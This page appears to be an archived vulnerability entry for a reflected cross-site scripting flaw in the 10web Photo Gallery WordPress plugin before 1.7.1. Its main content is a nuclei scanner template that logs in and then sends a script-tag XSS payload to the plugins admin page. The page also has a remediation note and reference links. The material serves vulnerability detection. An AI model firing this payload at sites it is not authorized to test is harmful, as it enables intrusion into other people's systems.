---
title: 'photo-gallery-xss: Photo Gallery < 1.7.1 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: 10web
product: Photo Gallery
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/photo-gallery-xss.yaml
biupoc_url: https://poc.biu.life/ti/YYKT8fUH54Tbx84I73Z-m26WKRR2Husa4NNtbD-3nl7ZRcXMvceW0JdEg7wHVldE8sbW-4ub0s4pn70rfg3-0TipFQujBZE_yWK3Jy3EcSs
references:
- https://wpscan.com/vulnerability/e9f9bfb0-7cb8-4f92-b436-f08442a6c60a/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/photo-gallery/photo-gallery-170-reflected-cross-site-scripting
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-image-gallery-responsive-photo-gallery-cross-site-scripting-1-7-0/
- https://ci.moraine.oh.us/wp-content/plugins/photo-gallery/readme.txt
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/gallery-images/image-gallery-responsive-photo-gallery-170-reflected-cross-site-scripting-via-thumbtext
- https://seguridadwp.es/vulnerabilidades-wp/2022/08/photo-gallery-xss-1-7-1-83ca1e63
- https://feedly.com/cve/CVE-2022-2375
---

# photo-gallery-xss: Photo Gallery < 1.7.1 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YYKT8fUH54Tbx84I73Z-m26WKRR2Husa4NNtbD-3nl7ZRcXMvceW0JdEg7wHVldE8sbW-4ub0s4pn70rfg3-0TipFQujBZE_yWK3Jy3EcSs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Photo Gallery
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The plugin does not escape some URLs before outputting them back in attributes, leading to Reflected Cross-Site Scripting.

## PoC

```yaml
id: photo-gallery-xss

info:
  name: Photo Gallery < 1.7.1 - Cross-Site Scripting
  author: ritikchaddha
  severity: medium
  description: |
    The plugin does not escape some URLs before outputting them back in attributes, leading to Reflected Cross-Site Scripting.
  remediation: This is resolved in release 1.7.1.
  reference:
    - https://wpscan.com/vulnerability/e9f9bfb0-7cb8-4f92-b436-f08442a6c60a
    - https://wordpress.org/plugins/photo-gallery/advanced/
  classification:
    cpe: cpe:2.3:a:10web:photo_gallery:*:*:*:*:wordpress:*:*:*
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 2
    vendor: 10web
    product: photo_gallery
    publicwww-query: "/wp-content/plugins/photo-gallery"
  tags: wpscan,wp,wp-plugin,wordpress,xss,photo-gallery,authenticated,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/plugins.php?%22%3E%3Cscript%3Ealert%28%2FXSS%2F%29%3C%2Fscript%3E HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - '><script>alert(/XSS/)</script>'
          - 'Installed Plugins'
        condition: and

      - type: word
        part: header_2
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a0047304502207ac2e136ec9107d3ff5194a1b2c63dabf2265abc3422e085765a401c7151b1cd022100ec211e9cf46176db9da58cca6e9857d2c3480a019f6454696906446047be7638:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_photo-gallery-xss-photo-gallery-1-7-1-cross-site-scripting.yaml`](../../pocs/2025/2025_photo-gallery-xss-photo-gallery-1-7-1-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/photo-gallery-xss.yaml
- https://wpscan.com/vulnerability/e9f9bfb0-7cb8-4f92-b436-f08442a6c60a/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/photo-gallery/photo-gallery-170-reflected-cross-site-scripting
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-image-gallery-responsive-photo-gallery-cross-site-scripting-1-7-0/
- https://ci.moraine.oh.us/wp-content/plugins/photo-gallery/readme.txt
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/gallery-images/image-gallery-responsive-photo-gallery-170-reflected-cross-site-scripting-via-thumbtext
- https://seguridadwp.es/vulnerabilidades-wp/2022/08/photo-gallery-xss-1-7-1-83ca1e63
- https://feedly.com/cve/CVE-2022-2375
